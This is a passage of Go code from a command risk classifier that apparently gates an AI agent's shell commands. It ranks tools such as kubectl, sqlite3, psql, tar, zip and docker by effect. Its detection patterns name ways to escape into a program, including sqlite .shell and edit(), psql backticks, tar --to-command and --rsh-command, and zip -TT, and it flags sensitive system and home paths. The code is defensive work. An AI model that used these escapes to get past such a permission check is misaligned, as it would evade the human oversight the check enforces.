	if len(verbs) == 0 {
		return Safe
	}
	verb := verbs[0]
	var sub string
	if len(verbs) > 1 {
		sub = verbs[1]
	}
	// helm hands the rendered manifests to the named post-renderer program.
	if first == "helm" {
		for _, tok := range tokens[1:] {
			if tok == "--post-renderer" || strings.HasPrefix(tok, "--post-renderer=") {
				return CodeExecution
			}
		}
	}
	switch first {
	case "kubectl":
		switch verb {
		case "get", "describe", "logs", "top", "explain",
			"api-resources", "api-versions", "cluster-info",
			"config", "version", "diff", "auth", "wait":
			// auth reconcile creates and updates RBAC objects.
			if verb == "auth" && sub == "reconcile" {
				return SystemWrite
			}
			return NetworkEgress
		case "exec", "attach", "run", "debug", "port-forward", "proxy", "cp":
			return CodeExecution
		case "apply", "create", "delete", "replace", "patch", "scale",
			"rollout", "annotate", "label", "taint", "drain", "cordon",
			"uncordon", "expose":
			return SystemWrite
		}
	case "helm":
		switch verb {
		case "list", "ls", "status", "show", "get", "history",
			"version", "env", "search", "template", "lint", "diff":
			return NetworkEgress
		case "install", "upgrade", "uninstall", "rollback", "push":
			return SystemWrite
		}
	case "terraform":
		switch verb {
		case "plan", "validate", "fmt", "show", "output", "version",
			"providers", "console", "graph", "state":
			// state rm/mv/push/replace-provider edit the state in place.
			if verb == "state" {
				switch sub {
				case "rm", "mv", "push", "replace-provider":
					return SystemWrite
				}
			}
			return NetworkEgress
		case "apply", "destroy", "import", "taint", "untaint":
			return SystemWrite
		}
	}
	return Unknown
}

func interpreterIsSyntaxCheck(first string, tokens []string) bool {
	switch first {
	case "php":
		return hasAny(tokens, "-l", "--syntax-check") && syntaxCheckArgumentsOnly(tokens, "-l", "--syntax-check")
	case "ruby":
		return hasAny(tokens, "-c") && syntaxCheckArgumentsOnly(tokens, "-c")
	case "node":
		return hasAny(tokens, "--check", "-c") && syntaxCheckArgumentsOnly(tokens, "--check", "-c")
	}
	return false
}

func sqliteRunsShell(tokens []string) bool {
	for _, tok := range tokens[1:] {
		low := strings.ToLower(tok)
		if strings.Contains(low, ".shell") || strings.Contains(low, ".system") || strings.Contains(low, ".read") || strings.Contains(low, ".load") || strings.Contains(low, "load_extension") || strings.Contains(low, "-init") {
			return true
		}
		if sqliteScriptRunsProgram(tok) {
			return true
		}
	}
	// sqlite3 executes dot-commands read from stdin, so a script fed by an
	// input redirect runs like `sh < script`. Here-strings and here-documents
	// carry their text on the command line and are scanned as tokens above.
	for i := 1; i+1 < len(tokens); i++ {
		switch tokens[i] {
		case "<", "<>":
			if tokens[i+1] != "/dev/null" {
				return true
			}
		case "<&":
			if tokens[i+1] != "-" {
				return true
			}
		}
	}
	return false
}

// sqliteStdinRunsProgram reports whether the input a pipeline feeds sqlite3
// can run a program: a static echo/printf payload is scanned for program
// launchers; any other producer's output is unknown and fails closed.
func sqliteStdinRunsProgram(upstream [][]string) bool {
	text, ok := staticPipeText(upstream)
	return !ok || sqliteScriptRunsProgram(text)
}

// sqliteEditCall matches the sqlite3 shell's edit() SQL function, which runs
// an editor (or the program named by its second argument) on a value.
var sqliteEditCall = regexp.MustCompile(`(?i)\bedit\s*\(`)

// sqliteProgramDotCommands are the dot-commands that run a program outright.
// The shell accepts any prefix of a dot-command name (`.sh`, `.sy`), so a
// prefix of one of these counts.
var sqliteProgramDotCommands = []string{"shell", "system", "read", "load"}

// sqliteScriptRunsProgram reports whether text holding sqlite3 shell input (an
// argument, a -cmd value, or a script fed on stdin) runs a program: a
// dot-command line naming .shell/.system/.read/.load in any abbreviation, a
// dot-command with a `|cmd` argument (.import, .once, .output and .read pipe
// through a program), or the edit() SQL function. Lines are split on
// newlines and on `;` (the tokenizer folds a quoted newline into `;`), which
// may flag a dot that only follows a statement on the same line: failing
// closed there costs a prompt.
func sqliteScriptRunsProgram(text string) bool {
	if sqliteEditCall.MatchString(text) {
		return true
	}
	for _, line := range strings.FieldsFunc(text, func(r rune) bool { return r == '\n' || r == ';' }) {
		line = strings.TrimLeft(line, " \t\r")
		if !strings.HasPrefix(line, ".") {
			continue
		}
		fields := strings.Fields(line[1:])
		if len(fields) == 0 {
			continue
		}
		name := strings.ToLower(fields[0])
		for _, cmd := range sqliteProgramDotCommands {
			if strings.HasPrefix(cmd, name) {
				return true
			}
		}
		for _, arg := range fields[1:] {
			if strings.HasPrefix(strings.TrimLeft(arg, `'"`), "|") {
				return true
			}
		}
	}
	return false
}

// isDBClient reports whether name is a PostgreSQL or MySQL command-line client.
func isDBClient(name string) bool {
	switch name {
	case "psql", "mysql", "mariadb", "pgcli", "mycli":
		return true
	}
	return false
}

// dbClientRunsShell reports whether a database client invocation carries a
// command that executes a local program. The network class stays for plain
// queries; only these escapes are code execution.
func dbClientRunsShell(name string, tokens []string) bool {
	if !isDBClient(name) {
		return false
	}
	for _, tok := range tokens[1:] {
		if dbClientShellText(tok) || strings.HasPrefix(tok, "--pager") || (name == "psql" && psqlBacktickExec(tok)) {
			return true
		}
	}
	return false
}

// dbClientStdinRunsShell reports whether the static text an echo/printf
// producer pipes into a database client carries a local-program escape.
func dbClientStdinRunsShell(name string, upstream [][]string) bool {
	if !isDBClient(name) {
		return false
	}
	if text, ok := staticPipeText(upstream); ok && (dbClientShellText(text) || (name == "psql" && psqlBacktickExec(text))) {
		return true
	}
	if name == "psql" && len(upstream) == 1 && len(upstream[0]) > 1 {
		stage := upstream[0]
		if unwrapped, _ := unwrapWrappers(stage); len(unwrapped) > 0 {
			stage = unwrapped
		}
		if verb := commandName(stage[0]); verb == "echo" || verb == "printf" {
			for _, arg := range stage[1:] {
				if psqlBacktickExec(arg) {
					return true
				}
			}
		}
	}
	return false
}

func classifyDirenv(tokens []string) RiskClass {
	for _, tok := range tokens[1:] {
		if strings.HasPrefix(tok, "-") {
			continue
		}
		switch tok {
		case "exec":
			return CodeExecution
		case "allow", "permit", "deny", "revoke":
			return Persistence
		case "status", "version", "help", "hook", "export", "stdlib":
			return Safe
		default:
			return Unknown
		}
	}
	return Safe
}

func versionManagerMutates(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if strings.HasPrefix(tok, "-") {
			continue
		}
		switch tok {
		case "install", "uninstall", "global", "local", "shell", "rehash":
			return true
		}
		return false
	}
	return false
}

func opensslContactsRemote(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if strings.HasPrefix(tok, "-") {
			continue
		}
		switch tok {
		case "s_client", "s_server", "s_time", "ocsp":
			return true
		}
		return false
	}
	return false
}

func rustupMutates(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if strings.HasPrefix(tok, "-") {
			continue
		}
		switch tok {
		case "install", "update", "uninstall", "self", "toolchain", "target", "component", "override":
			return true
		}
		return false
	}
	return false
}

func hostPkgMutates(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if strings.HasPrefix(tok, "-") {
			continue
		}
		switch tok {
		case "install", "reinstall", "uninstall", "upgrade",
			"dist-upgrade", "full-upgrade", "remove", "purge",
			"autoremove", "update", "tap":
			return true
		}
	}
	return false
}

func dpkgInstalls(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if tok == "-i" || tok == "--install" || strings.HasPrefix(tok, "--install=") {
			return true
		}
		if strings.HasPrefix(tok, "-") && !strings.HasPrefix(tok, "--") && strings.Contains(tok[1:], "i") {
			return true
		}
	}
	return false
}

func uvIsInstall(tokens []string) bool {
	var args []string
	for _, tok := range tokens[1:] {
		if !strings.HasPrefix(tok, "-") {
			args = append(args, tok)
		}
	}
	if len(args) == 0 {
		return false
	}
	switch args[0] {
	case "sync", "add", "remove":
		return true
	case "pip":
		return len(args) > 1 && (args[1] == "install" || args[1] == "uninstall")
	case "tool":
		return len(args) > 1 && (args[1] == "install" || args[1] == "uninstall")
	case "python":
		return len(args) > 1 && args[1] == "install"
	}
	return false
}

// tarCommandLongOptions are GNU tar long options whose value names a program
// tar executes (compression filter, per-member pipe, volume-change script,
// checkpoint action, remote shell / rmt helpers).
var tarCommandLongOptions = []string{
	"--use-compress-program", "--to-command", "--info-script", "--new-volume-script",
	"--checkpoint-action", "--rsh-command", "--rmt-command",
}

// tarOptions is the GNU tar option grammar the classifier reads: the short
// letters that take a value (-f, -C, -I, -F, ...) and the long options it
// needs to recognise. Abbreviations are accepted as getopt_long does, and `--`
// is not an end of options for the predicates built on it, so a program option
// cannot hide behind one.
var tarOptions = optSpec{
	short: "gCTXfFLbHVIKN",
	long: longTable("use-compress-program to-command info-script new-volume-script checkpoint-action "+
		"rsh-command rmt-command directory file", "checkpoint list remove-files create append update catenate concatenate"),
	abbrev:         true,
	ignoreDashDash: true,
}

// tarRunsCommand reports whether a tar invocation names a program for tar to
// execute. GNU tar accepts any unambiguous prefix of a long option, so a token
// that is a prefix of a command-taking option is flagged (an ambiguous prefix
// is a tar error anyway). Short letters are scanned inside bundled clusters
// (-xIf prog) and in the old-style first operand (tar xIf prog a.tar), where
// the option values arrive as later words.
func tarRunsCommand(tokens []string) bool {
	r := tarOptions.parse(tokens[1:])
	for _, o := range r.opts {
		switch {
		case o.is("-I", "-F"):
			return true
		case o.is(tarCommandLongOptions...):
			// A checkpoint action other than exec runs nothing.
			if o.is("--checkpoint-action") && o.has && o.end == o.at && !strings.HasPrefix(o.value, "exec") {
				continue
			}
			return true
		}
	}
	// Old-style first operand: every letter is an option, its values come from
	// later words.
	return r.operandAt == 0 && strings.ContainsAny(r.operands[0], "IF")
}

// zipLongOptions are the long options of zip that share a prefix with
// --unzip-command, so an abbreviation resolves only when it is unambiguous.
var zipLongOptions = []string{"unzip-command", "unicode", "update"}

// cpioLongOptions are the long options of GNU cpio that share a prefix with
// the remote-shell and remote-tape options (`--re` is ambiguous, `--rs` is not).
var cpioLongOptions = []string{
	"rsh-command", "rmt-command", "rename", "rename-batch-file",
	"renumber-inodes", "reset-access-time",
}

// zipRunsCommand reports whether zip is given a test command (-TT CMD, also
// fused as -TTCMD) or its long spelling, which GNU-style parsing accepts as any
// unambiguous prefix.
func zipRunsCommand(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if tok == "--" {
			break
		}
		if strings.HasPrefix(tok, "-TT") {
			return true
		}
		if name, _, _, ok := resolveLongOption(tok, zipLongOptions); ok && name == "unzip-command" {
			return true
		}
	}
	return false
}

// zipValueShorts are the zip short options that take a value (fused or as the
// next word), so letters after them in a cluster are not options.
const zipValueShorts = "bnPZsOxit"

// zipMovesSources reports whether zip runs in move mode (-m, also inside a
// cluster such as -rm, or --move and its prefixes), which deletes every
// source file after adding it to the archive.
func zipMovesSources(tokens []string) bool {
	for _, tok := range tokens[1:] {
		switch {
		case tok == "--":
			return false
		case strings.HasPrefix(tok, "--"):
			if name, _, _ := strings.Cut(tok[2:], "="); len(name) >= 2 && strings.HasPrefix("move", name) {
				return true
			}
		case isShortFlagToken(tok):
			for _, c := range tok[1:] {
				if c == 'm' {
					return true
				}
				if strings.ContainsRune(zipValueShorts, c) {
					break
				}
			}
		}
	}
	return false
}

// sevenZipNames are the 7-Zip command-line front ends.
var sevenZipNames = map[string]bool{"7z": true, "7za": true, "7zz": true, "7zr": true}

// sevenZipDeletesSources reports whether a 7-Zip invocation carries -sdel
// (switches are case-insensitive), which deletes the files after archiving.
func sevenZipDeletesSources(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if tok == "--" {
			return false
		}
		if strings.EqualFold(tok, "-sdel") {
			return true
		}
	}
	return false
}

// cpioRunsCommand reports whether cpio names a remote-shell or remote-tape
// program. GNU cpio accepts any unambiguous long-option prefix.
func cpioRunsCommand(tokens []string) bool {
	for _, tok := range tokens[1:] {
		if tok == "--" {
			break
		}
		if name, _, _, ok := resolveLongOption(tok, cpioLongOptions); ok && (name == "rsh-command" || name == "rmt-command") {
			return true
		}
	}
	return false
}

func killTargetsInitOrBroadcast(tokens []string) bool {
	skipNext := false
	afterDashDash := false
	for _, tok := range tokens[1:] {
		if skipNext {
			skipNext = false
			continue
		}
		if tok == "--" {
			afterDashDash = true
			continue
		}
		if !afterDashDash {
			switch tok {
			case "-s", "-n", "--signal":
				skipNext = true
				continue
			}
			if strings.HasPrefix(tok, "--signal=") {
				continue
			}
			// -TERM / -9 / -HUP are signals. -1 (in any numeric spelling,
			// -01 included) is left for the pid check so `kill -- -1` and a
			// bare `-1` operand escalate.
			if strings.HasPrefix(tok, "-") {
				if n, err := strconv.Atoi(tok); err != nil || n != -1 {
					continue
				}
			}
		}
		if n, err := strconv.Atoi(tok); err == nil && (n == 1 || n == -1) {
			return true
		}
	}
	return false
}

// classifyContainerCLI classifies docker / docker-compose by effect.
// Inspect/list is safe; run/exec/build/compose up executes image code;
// pull/push is egress; prune and image/volume deletion are hard to undo.
// Unrecognised verbs stay unknown (deny).
func classifyContainerCLI(first string, tokens []string) RiskClass {
	verbs := containerVerbPath(first, tokens)
	if containerRunsImage(verbs) {
		return CodeExecution
	}
	if containerContactsRemote(verbs) {
		return NetworkEgress
	}
	if containerIsHardMutation(verbs, tokens) {
		return SystemWrite
	}
	if formattingMutates(first, tokens) {
		return LocalWrite
	}
	if containerIsKnownLocal(verbs) {
		return Safe
	}
	return Unknown
}

// containerGlobalOptions are the docker-style options that may precede the
// verb. The verb is the first operand.
var containerGlobalOptions = optSpec{
	short: "Hcl",
	long:  valueOpts("host context log-level config tlscacert tlscert tlskey"),
	posix: true,
}

// containerComposeOptions are the options that may precede a compose verb or
// the sub-verb of a container group.
var containerComposeOptions = optSpec{
	short: "fpH",
	long: valueOpts("file project-name profile env-file project-directory ansi parallel progress " +
		"host context log-level tlscacert tlscert tlskey"),
	posix: true,
}

// containerGlobalFlagsWithArg lists the value-taking spellings of the global
// options, for callers that compare whole words.
var containerGlobalFlagsWithArg = containerGlobalOptions.valueFlags()

func containerVerbPath(first string, tokens []string) []string {
	if first == "docker-compose" {
		rest := containerComposeOptions.parse(tokens[1:]).args()
		if len(rest) == 0 {
			return []string{"compose"}
		}
		return []string{"compose", rest[0]}
	}
	rest := containerGlobalOptions.parse(tokens[1:]).args()
	if len(rest) == 0 {
		return nil
	}
	cmd := rest[0]
	switch cmd {
	case "compose", "container", "image", "volume", "network",
		"system", "builder", "buildx", "plugin", "context",
		"manifest", "secret", "config":
		sub := containerComposeOptions.parse(rest[1:]).args()
		if len(sub) == 0 {
			return []string{cmd}
		}
		return []string{cmd, sub[0]}
	default:
		return []string{cmd}
	}
}

func containerVerb(verbs []string) (group, cmd string) {
	if len(verbs) == 0 {
		return "", ""
	}
	if len(verbs) == 1 {
		return "", verbs[0]
	}
	return verbs[0], verbs[1]
}

func containerRunsImage(verbs []string) bool {
	group, cmd := containerVerb(verbs)
	switch group {
	case "":
		switch cmd {
		case "run", "exec", "build", "create", "attach":
			return true
		}
	case "compose":
		switch cmd {
		case "up", "run", "exec", "build", "create", "watch":
			return true
		}
	case "container":
		switch cmd {
		case "run", "exec", "create", "attach":
			return true
		}
	case "image", "buildx", "builder":
		return cmd == "build" || cmd == "bake"
	}
	return false
}

func containerContactsRemote(verbs []string) bool {
	group, cmd := containerVerb(verbs)
	switch group {
	case "":
		switch cmd {
		case "pull", "push", "login", "logout", "search":
			return true
		}
	case "compose", "image":
		return cmd == "pull" || cmd == "push"
	case "manifest":
		return cmd == "push" || cmd == "inspect"
	}
	return false
}

func containerIsHardMutation(verbs []string, tokens []string) bool {
	group, cmd := containerVerb(verbs)
	if group == "compose" && cmd == "down" {
		for _, tok := range tokens {
			if tok == "-v" || tok == "--volumes" || tok == "--rmi" || strings.HasPrefix(tok, "--rmi=") {
				return true
			}
		}
		return false
	}
	if cmd == "prune" {
		return true
	}
	switch group {
	case "":
		return cmd == "rmi"
	case "image":
		return cmd == "rm" || cmd == "rmi"
	case "volume":
		return cmd == "rm"
	}
	return false
}

func containerIsKnownLocal(verbs []string) bool {
	if len(verbs) == 0 {
		return true // docker --help / docker --version
	}
	group, cmd := containerVerb(verbs)
	if group == "" {
		switch cmd {
		case "ps", "images", "logs", "inspect", "version", "info",
			"events", "top", "stats", "port", "history", "diff",
			"stop", "rm", "kill", "pause", "unpause", "restart",
			"rename", "update", "wait", "start",
			"help", "completion":
			return true
		}
		return false
	}
	switch group {
	case "compose":
		switch cmd {
		case "ps", "logs", "config", "images", "version", "ls", "list",
			"down", "stop", "rm", "pause", "unpause", "restart", "kill",
			"start", "port", "top", "events":
			return true
		}
	case "container":
		switch cmd {
		case "ls", "ps", "logs", "inspect", "stats", "top", "port",
			"diff", "wait", "stop", "rm", "kill", "pause", "unpause",
			"restart", "rename", "start":
			return true
		}
	case "image":
		switch cmd {
		case "ls", "inspect", "history":
			return true
		}
	case "volume", "network", "plugin", "context", "secret", "config":
		switch cmd {
		case "ls", "inspect", "list":
			return true
		}
	case "system":
		return cmd == "df" || cmd == "info" || cmd == "events"
	case "buildx", "builder":
		return cmd == "version" || cmd == "ls" || cmd == "inspect"
	case "manifest":
		return false // inspect is network above
	}
	return false
}

// touchesSystemPath reports whether any token names a sensitive path (an
// argument or a redirect target alike). It is intentionally broader than the
// redirect-only scan in isSystemWrite — it catches reads/args such as
// `cat /etc/foo`, `cat ~/.bashrc`, or an unknown tool pointed at /usr — so both
// checks exist. It keeps the legacy trailing-slash system-prefix check and
// additionally uses ClassifyPath for home rc files and trust anchors.
func touchesSystemPath(tokens []string) bool {
	for _, tok := range tokens {
		if isRedirectToken(tok) {
			continue
		}
		if (isSystemPath(tok) && tok != "/etc/passwd" && Rank(classifyShellTokenPath(tok)) >= Rank(SystemWrite)) || shellPathIsHomeSensitive(tok) {
			return true
		}
	}
	return false
}

// isSystemPath returns true if the path targets a system directory.
var systemPathPrefixes = []string{"/etc/", "/usr/", "/bin/", "/lib/", "/lib32/", "/lib64/", "/libx32/", "/var/", "/opt/", "/boot/", "/sbin/"}

func isSystemPath(path string) bool {
	// The current user's home is theirs even when it sits under a system
	// prefix (a service account with HOME=/var/lib/svc); the protected paths
	// inside it are caught by shellPathIsHomeSensitive.
	for _, home := range currentHomeDirs() {
		if pathWithin(filepath.Clean(path), home) {
			return false
		}
	}
	for _, p := range systemPathPrefixes {
		if strings.HasPrefix(path, p) {
			return true
		}
	}
	return false
}

// ── Ranking ────────────────────────────────────────────────────────────

// Rank returns the severity order for priority comparison. Exported so
// consumers that enforce risk caps (e.g. the sub-agent maxRisk clamp) share
// this single ordering instead of mirroring it — a mirror silently drifts
// when a class is added, as happened with Unknown.
func Rank(cls RiskClass) int {
	switch cls {
	case Blocked:
		return 11
	case Destructive:
		return 10
	case Unknown:
		// Ranked above the prompt-level classes so a single unknown stage in
		// a pipeline/compound command dominates benign siblings (e.g.
		// `pip install x && weirdverb` stays deny-by-default), but below
		// Destructive/Blocked so those keep their more informative label.
		return 9
	case Persistence:
		// Deferred-execution writes outrank plain system writes: a
		// persistence target is a system write PLUS later execution.
		return 8
	case SystemWrite:
		return 7
	case UnreadExec:
		// Same "must prompt" tier as SystemWrite: executing an unread
		// script. Kept out of TrustShortcutAllowed separately.
		return 7
	case CodeExecution:
		return 6
	case NetworkUpload:
		// Local content leaving the machine, or a remote party gaining a
		// channel in, outranks plain egress (so the display summary and a
		// max_risk cap treat it as the worse of the two) but ranks below
		// code execution, which can do everything an upload can and more.
		return 5
	case NetworkEgress:
		return 4
	case Install:
		return 3
	case LocalWrite:
		return 2
	case Safe:
		return 1
	default:
		return 0
	}
}
